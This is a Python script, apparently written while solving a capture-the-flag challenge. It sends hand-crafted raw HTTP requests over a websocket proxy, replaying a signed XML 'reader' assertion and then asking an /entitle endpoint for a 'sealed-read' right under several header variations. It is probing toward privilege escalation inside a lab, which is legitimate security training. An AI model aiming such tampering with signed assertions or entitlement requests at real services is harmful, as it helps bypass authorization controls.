import asyncio, http.cookiejar, json, os, sys
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def raw_ws(raw_bytes):
    for attempt in range(3):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                await ws.send(raw_bytes)
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                return resp
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(2)
            else:
                raise

async def main():
    # First, let me capture exact bytes for a WORKING request (/verify)
    xml_body = '{"xml": "<Envelope><Assertion Id=\\"5a3ef445fbc484f5\\"><Role>reader</Role></Assertion><Signature Reference=\\"#5a3ef445fbc484f5\\">ff7bc3c3aeae4e01e0858a2d2ca5120ce8c7d9fe417be0d63049055611ba8d90</Signature></Envelope>"}'
    
    verify_req = (f'POST /verify HTTP/1.1\r\n'
                  f'Host: l\r\n'
                  f'Content-Type: application/json\r\n'
                  f'Content-Length: {len(xml_body)}\r\n'
                  f'Connection: close\r\n\r\n'
                  f'{xml_body}')
    
    verify_bytes = verify_req.encode('utf-8')
    print(f'Verify request bytes ({len(verify_bytes)}):')
    print(repr(verify_bytes[:500]))
    
    resp = await raw_ws(verify_bytes)
    resp_str = resp.decode('utf-8', errors='replace')
    body = resp_str.split('\r\n\r\n', 1)[1] if '\r\n\r\n' in resp_str else resp_str
    print(f'\nVerify response: {body}')
    identity = json.loads(body)['identity']
    
    # Now construct entitle with EXACT same style
    await asyncio.sleep(0.5)
    
    ent_body = json.dumps({"identity": identity, "xml": "<Rights><Right>sealed-read</Right></Rights>"})
    print(f'\nEntitle body: {ent_body}')
    print(f'Entitle body bytes: {repr(ent_body.encode("utf-8")[:200])}')
    
    entitle_req = (f'POST /entitle HTTP/1.1\r\n'
                   f'Host: l\r\n'
                   f'Content-Type: application/json\r\n'
                   f'Content-Length: {len(ent_body)}\r\n'
                   f'Connection: close\r\n\r\n'
                   f'{ent_body}')
    
    entitle_bytes = entitle_req.encode('utf-8')
    print(f'\nEntitle request bytes ({len(entitle_bytes)}):')
    
    resp = await raw_ws(entitle_bytes)
    resp_str = resp.decode('utf-8', errors='replace')
    print(f'\nEntitle full response:\n{resp_str}')
    
    # Let me also try with HTTP/1.0 specifically
    await asyncio.sleep(0.5)
    entitle_10 = (f'POST /entitle HTTP/1.0\r\n'
                  f'Host: l\r\n'
                  f'Content-Type: application/json\r\n'
                  f'Content-Length: {len(ent_body)}\r\n'
                  f'\r\n'
                  f'{ent_body}')
    resp = await raw_ws(entitle_10.encode('utf-8'))
    print(f'\nHTTP/1.0 Entitle:\n{resp.decode("utf-8", errors="replace")}')
    
    # What if the issue is that Content-Type needs to be specific?
    await asyncio.sleep(0.5)
    entitle_no_ct = (f'POST /entitle HTTP/1.1\r\n'
                     f'Host: l\r\n'
                     f'Content-Length: {len(ent_body)}\r\n'
                     f'Connection: close\r\n\r\n'
                     f'{ent_body}')
    resp = await raw_ws(entitle_no_ct.encode('utf-8'))
    print(f'\nNo Content-Type:\n{resp.decode("utf-8", errors="replace")}')

asyncio.run(main())
